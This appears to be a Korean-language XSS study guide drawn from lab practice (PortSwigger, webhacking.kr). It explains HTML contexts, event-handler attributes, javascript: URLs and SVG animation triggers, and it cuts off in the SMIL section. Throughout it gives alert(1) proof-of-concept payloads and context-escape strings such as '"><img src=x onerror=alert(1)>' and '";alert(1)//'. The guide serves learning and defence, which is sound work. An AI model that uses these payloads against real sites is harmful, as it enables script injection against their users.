# 📘 XSS 공격 재료 완전 설명서

> 웹 보안 공부용 — 용어 정리 + 체계 + 공격 자리 지도
> 직접 푼 XSS 랩들(PortSwigger XSS 트랙, webhacking.kr 관련 문제 등)에서 겪은 것들을 기반으로 정리
>
> **읽는 법:** 모르는 용어가 나오면 Part 1에서 번호 짚기. 랩 풀 때 Part 5(실행 4자리) 참조. 랩 끝난 뒤 Part 6에 "어느 자리였는지" 기록.
>
> **설명서 운영:** 새 랩/새 개념이 나올 때마다 여기 추가해서 자립적 참고자료로 유지.

---

## 📑 목차

- **Part 1. 용어 사전** — 각 용어 정의 + 예시 + 비유 + "언제 등장?"
  - A. 웹 기본 (HTML, 태그, 속성, 값, 콘텐츠)
  - B. 파싱 & 렌더링 (파싱, DOM, 문맥)
  - C. JavaScript (JS, 실행, 이벤트, 이벤트 핸들러, 트리거, eval)
  - D. URL (URL, 스킴, javascript:, 네비게이션)
  - E. SVG & SMIL
- **Part 2. HTML 구성 체계** — 큰 그림
- **Part 3. 태그 분류**
- **Part 4. 속성 분류** ★
- **Part 5. JS 실행 "4자리"** ★★
- **Part 6. 지금까지 푼 랩 해석표**
- **Part 7. 흔한 실수 분석** (왜 안 되는지)
- **Part 8. 자주 쓰는 공격 payload 패턴**
- **Part 9. 공격 설계 체크리스트**

---

# Part 1. 용어 사전

## A. 웹 기본

### 1. HTML (HyperText Markup Language)

> **한 줄:** 웹페이지의 **구조와 내용**을 적는 언어. "뭐가 있다"만 적지 "뭘 한다"는 못 적음.

```html
<!DOCTYPE html>
<!-- ↑ "이 문서는 HTML5 규격이다" 선언. 없으면 브라우저가 옛날 호환 모드로 동작.
     XSS 공격이랑은 직접 관계 없지만, 모든 HTML 문서에 있음. -->

<html>              <!-- 문서 전체를 감싸는 루트 태그 -->
  <head>            <!-- 메타 정보: 제목, CSS 링크, 스크립트 등 (화면에 안 보임) -->
    <title>제목</title>
  </head>
  <body>            <!-- 실제 화면에 보이는 콘텐츠 -->
    <h1>헤더</h1>
    <p>문단</p>
  </body>
</html>
```

**비유:** 집의 **설계도**. "여기 벽, 저기 창문"을 적어놓은 것. 설계도만으로는 집이 "움직이지" 않음 (움직이는 건 전기/수도 = JS).

**언제 등장?** 모든 XSS 공격의 기본 토대. HTML을 파싱한 결과가 DOM이고, 그 DOM에 내 코드를 심는 게 공격.

---

### 2. 태그 (Tag)

> **한 줄:** HTML의 기본 단위. `<이름>...</이름>` 꼴로 생겼음.

```html
<p>안녕</p>
<!-- 분해:
     ├─ <p>      : 열기 태그 (여기서 p 요소 시작)
     ├─ 안녕     : 콘텐츠 (p 요소 안의 내용)
     └─ </p>     : 닫기 태그 (여기서 p 요소 끝)
     
     이 전체가 "p 요소 하나"를 만듦. -->

<img src="cat.jpg">
<!-- 분해:
     ├─ img     : 태그 이름
     ├─ src=... : 속성 (하나의 속성)
     └─ 닫기 태그 없음
     
     ※ img는 "void element" (자기완결 태그).
        콘텐츠를 가질 수 없는 태그들은 닫기 태그가 없음.
        예: img, br, hr, input, meta, link -->
```

**종류별 요약:**
| 분류 | 예시 | 특징 |
|------|------|------|
| 콘텐츠 | `<p>`, `<div>`, `<span>` | 구조/텍스트 담기 |
| 미디어 | `<img>`, `<video>`, `<audio>`, `<svg>` | 리소스 표시 |
| 폼 | `<input>`, `<button>`, `<form>` | 사용자 입력 |
| 네비게이션 | `<a>`, `<iframe>`, `<form>` | 다른 URL로 이동 가능 |
| 특수 | `<script>`, `<style>` | 코드/스타일 삽입 |

**비유:** 설계도의 **구성 요소 종류**. 벽(div), 창문(img), 문(a), 전구(script)…

**언제 등장?** 공격 벡터 고를 때. "어떤 태그가 WAF를 통과하냐"가 첫 질문.

---

### 3. 속성 (Attribute) ★★

> **한 줄:** 태그 안에 추가되는 **"이름=값"** 쌍. 태그 자체의 설정/상태 정보.
> **XSS에서는 "이벤트 핸들러 속성"이 핵심 공격 자리**.

```html
<img src="cat.jpg" width="100" alt="고양이 사진" onerror="alert(1)">
<!-- ↑    ↑          ↑         ↑                 ↑
     태그  일반 속성   일반 속성  일반 속성          이벤트 핸들러 속성 ★
     이름  (리소스    (크기)    (대체 텍스트)     (에러 시 JS 실행)
          주소)
     
     각 속성은 "이름=값" 꼴:
       src   = "cat.jpg"       ← 이미지 주소
       width = "100"           ← 너비 100픽셀
       alt   = "고양이 사진"    ← 이미지 로드 실패 시 보여줄 글자
       onerror = "alert(1)"    ★ 에러 발생 시 실행할 JS 코드 (공격 자리) -->
```

**속성 3종류 (Part 4에서 상세):**
- 일반 속성 → JS 실행 못 함
- URL 속성 (`href`, `src`, `action`) → `javascript:` 가능 자리
- 이벤트 핸들러 속성 (`on*`) → ★ JS 실행 자리

**중요 — 값에 따옴표 쓰는 규칙:**
```html
<img src=cat.jpg>          <!-- 따옴표 생략 가능 (공백/특수문자 없을 때) -->
<img src="my cat.jpg">     <!-- 공백 있으면 따옴표 필수 -->
<img src='cat.jpg'>         <!-- 홑따옴표도 OK -->
```
WAF 우회할 때 가끔 따옴표 유무가 중요.

**비유:** 벽에 적는 **라벨**. "이 벽은 빨간색", "이 창문은 2층에 있음".

**언제 등장?** 거의 모든 XSS. "어느 속성에 넣을지"가 공격 설계의 90%.

---

### 4. 값 (Value)

> **한 줄:** 속성의 "=" 뒤에 오는 **실제 데이터**. 같은 글자라도 어느 속성의 값이냐에 따라 의미가 완전히 달라짐.

```html
<img src="alert(1)">
<!--      └──┬──┘
            값
            → src의 값이므로 "주소" 문자열로 해석됨
            → "alert(1)"이라는 이름의 파일을 찾으려 함 → 실패
            → 그냥 글자. 실행 안 됨. -->

<img onerror="alert(1)">
<!--          └──┬──┘
                값
                → onerror의 값이므로 "JS 코드"로 해석됨
                → 에러 발생 시 실제로 실행됨 → 경고창 ★ -->
```

**핵심 교훈:**
> **"alert(1)이라는 글자가 어디에 꽂히느냐"가 "실행되느냐"를 결정.**
> 일반 속성 값에 넣으면 그냥 글자. 이벤트 핸들러 값에 넣으면 코드.

**비유:** 노래방 책에 "사랑해요"라고 적으면 **글자**지만, 마이크 앞에서 "사랑해요~"라고 부르면 **노래**. 같은 단어도 **들어간 자리**가 의미를 바꿈.

**언제 등장?** 저번 랩들에서 `<text="alert(1)">` 같은 잘못된 시도할 때. 그 글자가 "실행 자리"가 아니라 그냥 **값 문맥**이라 실행 안 됐음.

---

### 5. 콘텐츠 (Content)

> **한 줄:** 태그 안에 들어있는 **텍스트나 다른 태그**.

```html
<p>이것은 콘텐츠</p>
<!--  └─────────┘
      p 태그의 콘텐츠 = "이것은 콘텐츠" 라는 텍스트  -->

<div>
  <p>중첩된 p</p>
</div>
<!-- div의 콘텐츠 = <p> 태그 전체 (즉, "다른 태그도 콘텐츠가 될 수 있음") -->

<text>alert(1)</text>
<!--    └─────┘
        text의 콘텐츠 = "alert(1)" 글자
        → 화면에 "alert(1)" 이라는 글자가 보일 뿐
        → 실행 안 됨 (콘텐츠는 JS 실행 자리가 아님) -->
```

**중요:** 콘텐츠는 보통 **그냥 글자로 표시**됨. 예외는 `<script>` 태그 — 얘만 콘텐츠를 **JS 코드로 실행**함.

**언제 등장?** `<script>` 안에 뭘 넣을지, 또는 콘텐츠 자리인데 왜 JS 실행 안 되는지 헷갈릴 때.

---

## B. 파싱 & 렌더링

### 6. 파싱 (Parsing)

> **한 줄:** 글자(텍스트)를 읽어서 **의미 있는 구조로 변환**하는 과정. "글자 → 요소".

```
브라우저가 받은 HTML 응답:
"<img src=x onerror=alert(1)>"     ← 그냥 문자열

    ↓ HTML 파서가 글자를 하나씩 읽음
    ↓ "< 가 왔네 → 태그 시작"
    ↓ "img 라는 이름이군"
    ↓ "src=x 라는 속성이 있네"
    ↓ "onerror=alert(1) 라는 이벤트 핸들러 속성 등록"
    ↓ "> 로 태그 끝"

진짜 <img> 요소 객체가 DOM에 생김 (메모리 안의 데이터 구조)
```

**중요 포인트:**
> **파싱 ≠ 실행.**
> - 파싱: 구조만 만듦 (요소 생성, 속성 등록)
> - 실행: 그 요소 안의 JS가 실제로 돌아감
>
> `<img onerror=alert(1)>`을 파싱하면 "img 요소 + onerror 속성이 등록된 상태"가 생기지만, alert(1)은 **아직 실행 안 됨**. src="x"의 로드가 실패해야(에러 이벤트 발생해야) 그제서야 실행됨.

**비유:** 설계도의 글자를 읽고 **실제 집을 지음**. 집을 다 지었다고 전등이 켜지는 건 아님. 스위치(이벤트) 켜야 전등이 들어옴.

**언제 등장?** "왜 내 페이로드가 안 터지냐" 디버깅할 때. 대부분은 "파싱은 됐는데 트리거가 안 걸려서"가 원인.

---

### 7. DOM (Document Object Model)

> **한 줄:** 브라우저가 HTML을 파싱해서 만든 **메모리 속 트리 구조**. JS가 이걸 조작해서 페이지를 바꿈.

```
HTML:
<html>
  <body>
    <h1>제목</h1>
    <p>문단</p>
  </body>
</html>

    ↓ 파싱

DOM 트리 (메모리 안):
html
└─ body
   ├─ h1  ─ "제목"
   └─ p   ─ "문단"
```

**JS로 DOM 조작 예:**
```javascript
document.getElementById("myDiv").innerHTML = "<img src=x onerror=alert(1)>";
//      ↑────────── DOM API ──────────↑   ↑─── 싱크 ───↑
//      "id가 myDiv인 요소를 찾아서"        "그 안에 HTML 삽입"
//
// 결과:
// 1) innerHTML에 들어간 문자열이 파싱됨
// 2) <img> 요소가 DOM 트리에 추가됨
// 3) 이미지 로드 시도 → "x" 없음 → 에러 → onerror 실행
```

**DOM API 자주 쓰는 것들:**
- `document.getElementById("id")` — id로 요소 찾기
- `document.querySelector(".class")` — CSS 선택자로 요소 찾기
- `element.innerHTML = "..."` — HTML로 삽입 (★ XSS 싱크)
- `element.textContent = "..."` — 글자로만 삽입 (안전)
- `document.cookie` — 현재 페이지 쿠키 (XSS 공격 타겟)
- `document.write("...")` — 문서에 직접 HTML 쓰기 (★ XSS 싱크)
- `location.href`, `location.hash`, `location.search` — URL 정보 (★ 소스로 자주 쓰임)

**비유:** 설계도(HTML)로 지어진 **실제 집**. JS는 이 집 안을 돌아다니며 가구를 바꿀 수 있음.

**언제 등장?** DOM XSS 랩 전부. 소스→싱크 추적할 때 DOM API 이름 확인 필수.

---

### 8. 문맥 / 컨텍스트 (Context) ★★

> **한 줄:** 내 입력이 **응답에서 어느 자리에 꽂히는가**. XSS에서 "뭐가 통과하냐"보다 먼저 봐야 할 것.

```html
<!-- 문맥 A: HTML 텍스트 문맥 (가장 공격하기 쉬움) -->
<p>검색어: [내입력]</p>
<!-- 공격: <img src=x onerror=alert(1)> 바로 삽입 가능 -->

<!-- 문맥 B: 속성 값 문맥 -->
<input value="[내입력]">
<!-- 공격: 먼저 "> 로 value 속성과 input 태그를 탈출해야 함
     예: "><img src=x onerror=alert(1)>
     해석: 
       value=" 로 입력 시작 → 내 "> 가 들어오면 value=""로 닫히고 >로 input 끝남
       그 뒤에 새 태그를 쓸 수 있음 -->

<!-- 문맥 C: JS 문자열 문맥 (script 태그 안) -->
<script>var q = "[내입력]";</script>
<!-- 공격: 먼저 '; 또는 "; 로 문자열을 탈출해야 함
     예: ";alert(1)//
     해석:
       "" 로 문자열 끝남 → ; 로 구문 끝남 → alert(1) 실행 → // 로 나머지 주석 -->

<!-- 문맥 D: URL 속성 문맥 -->
<a href="[내입력]">클릭</a>
<!-- 공격: javascript: 스킴 사용
     예: javascript:alert(1)
     해석: a href 안에 javascript: URL이 있으면 클릭 시 실행 -->

<!-- 문맥 E: JS 함수 인자 문맥 -->
<script>eval("[내입력]");</script>
<!-- 공격: 문자열 탈출 (문맥 C와 비슷)
     예: ");alert(1);("
     해석: 원래 함수 호출 끝내고, 내 코드 끼워넣고, 다시 함수 열기 -->
```

**문맥별 공격 전략 요약:**

| 문맥 | 공격 방법 | 예시 |
|------|-----------|------|
| HTML 텍스트 | 태그 바로 삽입 | `<img src=x onerror=alert(1)>` |
| 속성 값 | `">` 로 탈출 후 새 속성/태그 | `"><img src=x onerror=alert(1)>` |
| JS 문자열 | `'` 또는 `"` 로 문자열 탈출 | `';alert(1)//` |
| URL 속성 | `javascript:` 스킴 | `javascript:alert(1)` |
| JS 인자 | 괄호/따옴표 탈출 | `");alert(1);(` |

**디버깅 팁:**
- 응답 소스를 **Ctrl+U**(페이지 소스 보기)로 봐. F12 Elements는 이미 "렌더링 후" 상태라 거짓말함.
- 평범한 식별자(예: `TESTMARKER12345`)를 넣고 소스에서 Ctrl+F로 찾으면 문맥이 바로 보임.

**언제 등장?** 모든 XSS 랩. 가장 먼저 해야 할 분석.

---

## C. JavaScript

### 9. JavaScript (JS)

> **한 줄:** 웹페이지를 **"움직이게" 하는** 프로그래밍 언어.

```html
<script>
  // 경고창
  alert(1);
  
  // 변수 선언 + 대입
  var name = "청천";
  
  // 조건문
  if (name == "청천") {
    console.log("환영합니다");
  }
  
  // 함수 선언
  function greet(user) {
    return "Hello, " + user;
  }
  
  // DOM 조작
  document.title = "변경됨";
  document.body.innerHTML = "새 내용";
</script>
```

**HTML vs JS:**
| | HTML | JS |
|---|------|-----|
| 역할 | 구조/내용 | 동작/반응 |
| 비유 | 집의 골조/벽 | 집의 전기/수도 |
| 실행? | 안 함 (브라우저가 렌더링만) | 실행됨 (JS 엔진이 돌림) |
| 파서 | HTML 파서 | JavaScript 엔진 |

**언제 등장?** 모든 XSS는 결국 "JS를 실행시키는 것"이 목표. 어떤 JS 함수를 쓸지도 중요 (alert, print, location.href, fetch 등).

---

### 10. JS 실행 (Execution) ★

> **한 줄:** JS 코드가 **실제로 돌아가는** 순간. **"글자로 있는 것 ≠ 실행된 것"**.

```html
<!-- CASE 1: 그냥 글자로 있음 → 실행 안 됨 -->
<p>alert(1)</p>
<!-- p의 콘텐츠는 "alert(1)"이라는 글자. 화면에 글자가 보일 뿐. -->

<!-- CASE 2: JS 실행 자리에 있음 → 실행됨 -->
<script>alert(1)</script>
<!-- script 안은 JS 실행 자리. 즉시 실행됨. -->

<!-- CASE 3: 조건부 실행 자리에 있음 → 조건 만족 시 실행 -->
<img src=x onerror="alert(1)">
<!-- onerror는 "에러 시 실행할 JS" 자리.
     src=x가 로드 실패해야 비로소 실행됨. -->
```

**4가지 실행 자리 (Part 5에서 상세):**
1. `<script>` 안
2. 이벤트 핸들러 속성 안 (`on*`)
3. URL 속성의 `javascript:` 스킴
4. eval/setTimeout 같은 JS 함수 인자

**이 4곳이 전부야.** 다른 데 넣으면 그냥 글자.

**언제 등장?** 공격 안 터질 때 항상 돌아와서 확인: "내가 넣은 자리가 4곳 중 하나인가?"

---

### 11. 이벤트 (Event)

> **한 줄:** 브라우저에서 일어나는 **"사건"**.

**자주 쓰이는 이벤트들:**

| 이벤트 이름 | 언제 발생 | XSS에서 쓸모 |
|------------|----------|--------------|
| `click` | 요소 클릭 | 사용자 조작 필요 |
| `error` | 리소스 로드 실패 | ★ 자동 (src 가짜로 주면 터짐) |
| `load` | 리소스 로드 완료 | ★ 자동 (페이지/iframe 로드 시) |
| `focus` | 포커스 받음 | ★ `autofocus` 또는 URL `#id`로 자동화 |
| `mouseover` | 마우스 올림 | 사용자 조작 필요 |
| `resize` | 창/요소 크기 변경 | ★ iframe 크기 변경으로 자동화 |
| `submit` | 폼 제출 | 사용자 조작 필요 |
| `hashchange` | URL 해시 변경 | ★ `location.hash` 변경으로 자동화 |
| `begin` (SMIL) | SVG 애니메이션 시작 | ★ 자동 (파싱 즉시) |
| `end` (SMIL) | 애니메이션 종료 | ★ 자동 (dur 끝나면) |

**분류:**
- **자동 트리거 이벤트** (XSS에서 선호): error, load, resize, hashchange, begin, focus+autofocus
- **사용자 조작 필요** (XSS에서 비선호): click, mouseover, submit

**비유:** 집에서 일어나는 **사건들**. 초인종 울림(click), 전구 꺼짐(error), 문 열림(load)…

**언제 등장?** 공격 벡터 고를 때. "어떤 이벤트가 자동으로 터지나"가 핵심.

---

### 12. 이벤트 핸들러 (Event Handler)

> **한 줄:** 이벤트가 발생했을 때 **실행할 코드**를 미리 등록해둔 것. "이 사건 들으면 이거 실행"의 "이거".

```html
<!-- HTML 속성으로 등록 (★ XSS에서 주로 쓰는 방식) -->
<button onclick="alert('클릭됨')">누르기</button>
<!--         └──┬──┘ └──────┬──────┘
             이벤트      핸들러(실행할 코드)
             이름        
     해석: "click 이벤트가 발생하면 alert('클릭됨') 실행" -->

<!-- JS에서 등록 (addEventListener 방식) -->
<script>
  document.getElementById("btn").addEventListener("click", function() {
    alert("클릭됨");
  });
</script>
<!-- HTML 속성 방식이랑 효과는 같음. 다만 공격자가 쓸 일은 거의 없음
     (JS 실행 자리가 이미 있다는 뜻이니까 그냥 바로 공격 코드 쓰면 됨) -->
```

**비유:** "**초인종 울리면 → 문 열어라**"를 미리 적어둔 쪽지. 초인종(이벤트) 안 울리면 문(핸들러) 안 열림.

**언제 등장?** 모든 이벤트 핸들러 기반 XSS.

---

### 13. 이벤트 핸들러 속성 (Event Handler Attribute) ★★★

> **한 줄:** **"on"으로 시작하는 HTML 속성.** 그 안의 JS를 특정 이벤트 발생 시 실행.
> **XSS의 가장 흔한 공격 벡터.**

```html
<img src="x" onerror="alert(1)">
<!-- 분해:
     <img ...>              : 이미지 태그
     src="x"                : 이미지 주소 (일반 속성)
     onerror="alert(1)"    : 이벤트 핸들러 속성 ★
             └─┬─┘ └─┬─┘
               이름   값
     
     ↓ 단계별 작동
     
     1) 브라우저가 이 태그를 파싱 → <img> 요소 생성
     2) src="x"를 보고 "x라는 주소에서 이미지 로드 시도"
     3) "x"라는 파일 없음 → 로드 실패 → error 이벤트 발생
     4) onerror에 등록된 "alert(1)"가 JS 엔진으로 넘어가 실행
     5) 경고창 💥
     
     ★ 핵심: onerror는 "on + error" = "에러 이벤트의 핸들러 속성"
             → 이벤트가 터지는 순간 안의 값이 JS 코드로 실행됨 -->
```

**on + 이벤트명 = 핸들러 속성 이름:**
```
onclick      ← click 이벤트 핸들러
onerror      ← error 이벤트 핸들러
onload       ← load 이벤트 핸들러
onfocus      ← focus 이벤트 핸들러
onresize     ← resize 이벤트 핸들러
onhashchange ← hashchange 이벤트 핸들러
onbegin      ← begin 이벤트 핸들러 (SMIL)
...
```

**중요 차이 — 이벤트 핸들러 속성 vs 일반 속성:**
```html
<img title="alert(1)">
<!--  └─ 일반 속성. 그냥 "툴팁 글자". JS 실행 안 됨. -->

<img onerror="alert(1)">
<!--  └─ 이벤트 핸들러 속성. 에러 시 JS 실행. -->
```
**"on"으로 시작하느냐 아니냐가 결정적.** 이게 공격자/방어자 모두 가장 중요한 구분.

**분류:**
- **HTML 표준**: onclick, onerror, onload, onfocus, onresize, onmouseover ... (대략 100개)
- **SMIL 전용** (SVG 애니메이션): onbegin, onend, onrepeat

**비유:** 벽에 미리 적어둔 **자동화 지시서.** "불 켜지면 알람 울려" 같은 것.

**언제 등장?** XSS 랩의 90%. WAF 블랙리스트 통과 이벤트 찾기 + 자동 트리거 가능 여부 판단.

---

### 14. 트리거 (Trigger)

> **한 줄:** 이벤트를 **"발동시키는 방아쇠"**. 핸들러가 등록돼 있어도 트리거 안 되면 실행 안 됨.

```html
<button onclick="alert(1)">클릭</button>
<!--     └─ onclick의 트리거 = 사용자가 클릭
     피해자가 클릭을 안 하면 영원히 실행 안 됨. -->

<img src=x onerror="alert(1)">
<!--        └─ onerror의 트리거 = 이미지 로드 실패
     src=x라는 주소에 이미지 없음 → 로드 실패 → 자동 트리거.
     파싱 즉시 터짐. -->

<body onresize="alert(1)">
<!--   └─ onresize의 트리거 = 창 크기 변경
     피해자가 창 크기 안 바꾸면 안 터짐.
     공격자가 iframe 안에 넣고 iframe 크기 바꿔서 강제 트리거 가능. -->

<svg><animate onbegin="alert(1)" attributename=x dur=1s /></svg>
<!--           └─ onbegin의 트리거 = 애니메이션 시작
     SVG 파싱 즉시 애니메이션 시작 → 자동 트리거. -->

<xyz id=a onfocus="alert(1)" tabindex=1>
<!--       └─ onfocus의 트리거 = 포커스 받음
     피해자가 요소 클릭하거나 Tab 눌러야 함.
     하지만 URL 끝에 #a 붙이면 브라우저가 자동으로 그 id로 이동 + 포커스 → 자동 트리거.
     (하지만 폼으로 제출하면 # 이 %23 으로 인코딩돼 fragment 기능 상실) -->
```

**자동 트리거 이벤트 모음 (★ 공격에서 선호):**
| 이벤트 | 트리거 방법 |
|--------|-----------|
| onerror | 가짜 src 주면 자동 |
| onload | 페이지/iframe 로드 시 자동 |
| onresize | iframe 안에 넣고 iframe 크기 변경 |
| onfocus | URL `#id` + id/tabindex 조합 |
| onhashchange | `location.hash` 변경 |
| onbegin (SMIL) | 애니메이션 파싱 즉시 자동 |
| onanimationstart (CSS) | CSS 애니메이션 자동 시작 |

**사용자 조작 트리거 (피해자 유도 필요):**
| 이벤트 | 트리거 방법 |
|--------|-----------|
| onclick | 피해자가 클릭 |
| onmouseover | 피해자가 마우스 올림 |
| onsubmit | 피해자가 폼 제출 |

**비유:** 총의 **방아쇠**. 자동 트리거는 "자동 격발 장치", 사용자 트리거는 "사람이 당겨야 격발".

**핵심 원칙:**
> **"WAF 통과 ≠ 실행된다".**
> 통과한 이벤트 핸들러 중 **자동 트리거 가능한 것**을 골라야 함.
> onabort 같은 거 뚫어도 트리거 조건이 안 생기면 무용지물.

**언제 등장?** 공격 안 터질 때. "이벤트는 등록됐는데 왜 안 터져?" 하면 트리거 조건 확인.

---

### 15. eval(), setTimeout(), Function() — JS "코드 실행 함수"

> **한 줄:** **문자열을 JS 코드로 실행하는 함수들.** DOM XSS에서 자주 쓰이는 싱크.

```javascript
// eval: 문자열을 JS 코드로 바로 실행
eval("alert(1)");
//     └──┬──┘
//       이게 JS 코드가 돼서 실행됨 → 경고창
//
// 위험 상황: 서버가 반환한 JSON을 eval로 파싱
//   eval('var obj = ' + this.responseText);
//                      └────┬─────┘
//                      내가 조종할 수 있는 문자열
//                      → 여기에 코드 삽입하면 그대로 실행됨

// setTimeout: 지정 시간 뒤에 실행
setTimeout("alert(1)", 1000);
//          └──┬──┘    └┬┘
//          JS 코드    ms
//          → 1초 뒤에 "alert(1)"이 JS로 실행됨

// setTimeout의 대안 (더 자주 쓰임):
setTimeout(function() { alert(1); }, 1000);  // 함수로 넘기면 안전

// new Function: 문자열로 함수 만들어서 실행
new Function("alert(1)")();
//            └──┬──┘    └┘
//           함수 몸체   호출
//           → 함수 만들자마자 호출 → 실행
```

**왜 위험:**
내 입력이 이 함수들의 **인자**로 들어가면 **글자가 코드가 됨.**

**방어:**
- eval 쓰지 말고 JSON.parse 쓰기
- setTimeout에 문자열 대신 함수 넘기기
- 입력을 escape

**비유:** 노래방의 **곡 재생 버튼**. 글자(노래 제목)를 넣으면 실제로 노래(코드)가 재생됨.

**언제 등장?** DOM XSS 랩, 특히 Reflected DOM XSS (eval sink). 서버는 데이터만 반사하는데 클라이언트 JS가 eval에 집어넣어서 터짐.

---

## D. URL 관련

### 16. URL (Uniform Resource Locator)

> **한 줄:** 자원의 **주소**. 여러 부분으로 쪼개짐.

```
https://example.com:8080/blog/post?id=42&page=1#comments
└──┬─┘ └────┬────┘└┬┘ └────┬───┘└──────┬─────┘└───┬───┘
  스킴      호스트  포트    경로       쿼리      fragment

각각의 의미:
├─ 스킴(scheme)     : "어떤 방식으로 가져올지"  → https, http, javascript, data 등
├─ 호스트(host)     : "어느 서버인지"            → example.com
├─ 포트(port)       : "서버의 몇번 문인지"       → 생략 시 https=443, http=80
├─ 경로(path)       : "서버 안 어디인지"         → /blog/post
├─ 쿼리(query)      : "서버에 추가 정보"         → ?id=42&page=1
│                    └─ 서버가 받아서 처리
└─ fragment         : "페이지 안 특정 위치"       → #comments
                    └─ 서버로 안 보냄. 브라우저만 사용.
                       <id="comments">인 요소로 자동 이동 + 포커스
```

**XSS에서 중요한 포인트:**
- **쿼리**는 서버로 가고, **fragment는 안 감.**
  - Reflected XSS는 쿼리로 반사됨
  - DOM XSS는 fragment도 자주 소스가 됨 (location.hash)
- **fragment**는 자동 포커스 유도에 쓰임 (`<xyz id=a>` + URL `#a`)

**언제 등장?** URL fragment를 이용한 공격, Reflected XSS 페이로드 조립.

---

### 17. URL 스킴 (Scheme)

> **한 줄:** URL 맨 앞에 붙는 **"어떤 방식으로"** 자원을 가져올지 지정.

```
https://...     ← 암호화된 HTTP (웹 표준)
http://...      ← 일반 HTTP (암호화 없음)
file:///...     ← 로컬 파일 열기
mailto:...      ← 이메일 클라이언트 열기
tel:...         ← 전화 걸기
javascript:...  ← ★ JS 코드 실행 (스킴 위치에 코드)
data:...        ← 데이터 자체를 URL 안에 넣기 (base64 등)
```

**javascript: 스킴 상세 → 다음 섹션 (18번).**

**언제 등장?** URL 속성에 뭘 넣을지 설계할 때.

---

### 18. javascript: 스킴 ★★

> **한 줄:** URL 자리에 `javascript:` + 코드를 넣으면, 브라우저가 그 URL로 **이동하는 대신 JS를 실행**함.

```html
<a href="javascript:alert(1)">클릭</a>
<!--      └──────┬──────┘
            javascript: 스킴 + JS 코드
     
     ↓ 단계별 작동
     
     1) 브라우저가 이 a 태그를 파싱
     2) href 속성에 URL 등록 ("javascript:alert(1)")
     3) 사용자가 링크 클릭 → 브라우저가 href로 "이동"하려 함
     4) href 스킴이 javascript: 라서 → 페이지 이동 대신 **JS 실행**
     5) alert(1) 실행 → 경고창 -->
```

**중요 — 모든 URL 속성이 javascript:를 "실행"하지 않음:**

| 태그 | 작동? | 이유 |
|------|------|------|
| `<a href="javascript:...">` | ✅ | 네비게이션 자리 (클릭 시) |
| `<iframe src="javascript:...">` | ✅ | 네비게이션 자리 (로드 시 자동) |
| `<form action="javascript:...">` | ✅ | 네비게이션 자리 (제출 시) |
| `window.location = "javascript:..."` | ✅ | JS로 네비게이션 (자동) |
| `<img src="javascript:...">` | ❌ | 이미지 로드 자리 (실행 안 함) |
| `<image href="javascript:...">` | ❌ | 이미지 로드 자리 (SVG의 image) |
| `<link href="javascript:...">` | ❌ | 리소스 참조 자리 |
| `<script src="javascript:...">` | ❌ | 리소스 참조 자리 |

**왜 이렇게 다름?**
- **네비게이션 태그**는 "이 URL로 이동" 작업을 함 → javascript:면 "이동 대신 실행"
- **리소스 로드 태그**는 "이 URL에서 데이터 가져옴" 작업을 함 → javascript:면 "데이터가 없네" 하고 실패. 실행 안 함.

**비유:** 보통 주소는 "거기로 이동하세요"인데, `javascript:`는 **"이동 대신 이 코드 실행하세요"** 특수 명령.

**언제 등장?** 네비게이션 태그가 허용될 때. jQuery href 랩이 대표 예.

---

### 19. 네비게이션 (Navigation)

> **한 줄:** 브라우저가 **다른 URL로 이동**하는 행위. 주소창도 바뀜.

```html
<!-- 네비게이션이 일어나는 상황들 -->

<a href="...">클릭</a>
<!-- 사용자 클릭 시 네비게이션 (사용자 조작) -->

<iframe src="..."></iframe>
<!-- iframe이 그 URL로 자동 네비게이션 (iframe 내부에서 — 자동) -->

<form action="..."><input type=submit></form>
<!-- 사용자가 제출 시 네비게이션 (사용자 조작) -->

<meta http-equiv="refresh" content="0;url=...">
<!-- 페이지 로드 시 자동 네비게이션 (자동) -->

<script>window.location = "...";</script>
<!-- JS 실행 시 즉시 네비게이션 (자동) -->
```

**임베드 vs 네비게이션** (저번 랩에서 배운 결정적 개념):

| | 임베드 | 네비게이션 |
|---|--------|------------|
| 뜻 | 한 페이지 **안에** 다른 페이지 끼워넣기 | 다른 페이지로 **이동** |
| 수단 | `<iframe>` | `window.location`, 링크 클릭 |
| 주소창 | 바깥 페이지 주소 그대로 | 이동한 페이지 주소로 바뀜 |
| X-Frame-Options가 막음? | ✅ (이게 그 방어의 역할) | ❌ (네비게이션은 못 막음) |
| 비유 | 창문 통해 옆집 보기 | 옆집에 걸어가기 |

**왜 중요:** X-Frame-Options가 iframe 임베드를 차단해도, `window.location`으로 피해자를 랩 URL로 **이동**시키는 건 못 막음. 이게 "all tags blocked except custom" 랩의 돌파구였음.

**언제 등장?** iframe이 X-Frame-Options로 차단될 때, exploit server 설계할 때.

---

## E. SVG & SMIL

### 20. SVG (Scalable Vector Graphics)

> **한 줄:** 코드로 그리는 **벡터 그래픽**. HTML 안에 바로 끼워 넣을 수 있는 유일한 "코드 이미지".

```html
<svg width="100" height="100" xmlns="http://www.w3.org/2000/svg">
  <!-- xmlns: SVG 네임스페이스 선언 (HTML 안에선 대부분 생략 가능) -->
  
  <circle cx="50" cy="50" r="40" fill="red" />
  <!-- 중심 (50,50)에 반지름 40인 빨간 원 -->
  
  <rect x="10" y="10" width="30" height="30" fill="blue" />
  <!-- (10,10)에서 시작하는 30x30 파란 사각형 -->
  
  <text x="20" y="80">SVG 글자</text>
  <!-- (20,80) 위치에 글자 그리기 -->
</svg>
```

**SVG vs 다른 이미지:**
| 유형 | 저장 방식 | HTML에 임베드 |
|------|-----------|---------------|
| JPG/PNG (비트맵) | 픽셀 정보 파일 | `<img src="cat.jpg">` |
| SVG (벡터) | 좌표/명령 텍스트 | `<svg>...</svg>` 바로 삽입 가능 ★ |

**SVG 자식 태그 종류:**
```
그리기 태그:     <circle>, <rect>, <line>, <ellipse>, <path>, <polygon>, <text>
애니메이션 태그: <animate>, <animateTransform>, <animateMotion>, <set>
구조 태그:       <g>(그룹), <defs>, <use>, <symbol>
이미지 태그:     <image> (SVG 안의 이미지 로드)
링크 태그:       <a> (SVG 안의 링크, HTML <a>랑 비슷)
```

**비유:** JPG가 "이미 찍힌 사진"이면, SVG는 "그리는 레시피". 브라우저가 레시피 읽고 그림.

**언제 등장?** SVG가 WAF 통과하는 랩에서. SVG 안의 요소들은 다른 WAF 규칙을 가질 수 있어서 우회 벡터가 됨.

---

### 21. SMIL (Synchronized Multimedia Integration Language)

> **한 줄:** SVG 안의 **애니메이션 시스템**. 1998년에 나온 별도의 W3C 표준이 SVG에 통합됨.

```html
<svg>
  <rect width=100 height=100 fill=red>
